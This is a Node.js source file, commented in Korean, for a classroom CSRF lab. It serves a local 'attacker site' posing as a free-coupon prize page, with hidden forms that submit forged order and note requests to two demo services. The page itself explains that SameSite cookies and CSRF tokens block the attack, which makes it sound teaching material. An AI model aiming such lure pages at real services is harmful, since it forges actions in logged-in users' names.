/**
 * attacker/server.js – 공격자 사이트 (http://127.0.0.1:3000)
 * ---------------------------------------------------------------------------
 * 강의 "세션 관리" 15~20p CSRF 실습의 Malicious Server 역할.
 * localhost 와 127.0.0.1 은 브라우저 입장에서 "다른 사이트" 이므로,
 * 이 페이지에서 서비스 A/B 로 보내는 POST 에는 SameSite=Lax 세션 쿠키가 붙지 않는다.
 * (실습 PC 내부 데모용 – 127.0.0.1 에만 바인딩)
 */
const http = require('node:http');

const PORT = Number(process.env.ATTACKER_PORT || 3000);
const A = process.env.SERVICE_A_URL || 'https://localhost:9000';
const B = process.env.SERVICE_B_URL || 'https://localhost:9001';

const page = `<!doctype html>
<html lang="ko"><head><meta charset="utf-8"><title>🎁 이벤트 당첨!</title>
<style>
  body{font-family:'Noto Sans KR','Malgun Gothic',sans-serif;background:#fff8f0;margin:0;padding:40px;color:#222}
  .box{max-width:720px;margin:auto;background:#fff;border:3px dashed #c92a2a;border-radius:16px;padding:28px;text-align:center}
  h1{color:#c92a2a} button{font-size:18px;padding:12px 22px;border-radius:8px;border:0;background:#c92a2a;color:#fff;cursor:pointer;margin:6px}
  code{background:#f1f3f5;padding:2px 6px;border-radius:4px} .small{font-size:13px;color:#666;text-align:left}
</style></head>
<body><div class="box">
  <div class="small">⚠️ 실습용 공격자 사이트 (origin: http://127.0.0.1:${PORT})</div>
  <h1>🎁 축하합니다! 무료 쿠폰 당첨</h1>
  <p>아래 버튼을 눌러 쿠폰을 받으세요</p>

  <!-- 숨겨진 폼: 피해자 브라우저가 서비스 A 로 "무선 키보드 5개 주문" POST 를 보내게 만든다 -->
  <form id="attack-a" method="POST" action="${A}/orders">
    <input type="hidden" name="productId" value="p2">
    <input type="hidden" name="qty" value="5">
    <input type="hidden" name="_csrf" value="guessed-token">
    <button type="submit" id="btn-attack-a">쿠폰 받기 (서비스 A 주문 위조)</button>
  </form>
  <!-- 서비스 B 에 메모 몰래 작성 -->
  <form id="attack-b" method="POST" action="${B}/notes">
    <input type="hidden" name="title" value="공격자가 몰래 쓴 메모">
    <input type="hidden" name="body" value="CSRF">
    <input type="hidden" name="_csrf" value="guessed-token">
    <button type="submit" id="btn-attack-b">포인트 받기 (서비스 B 메모 위조)</button>
  </form>

  <div class="small" style="margin-top:18px">
    <b>원리</b>: 피해자가 서비스에 로그인해 있어도, 이 사이트(<code>127.0.0.1</code>)는 서비스(<code>localhost</code>)와 다른 사이트이므로
    브라우저는 <code>SameSite=Lax</code> 세션 쿠키를 POST 에 붙이지 않습니다 → 서비스는 401 로 거부합니다.
    (추가로 폼 CSRF 토큰도 일치하지 않아 이중으로 막힙니다)
  </div>
</div></body></html>`;

http
  .createServer((req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(page);
  })
  .listen(PORT, '127.0.0.1', () => console.log(`[attacker] 공격자 사이트 → http://127.0.0.1:${PORT}`));
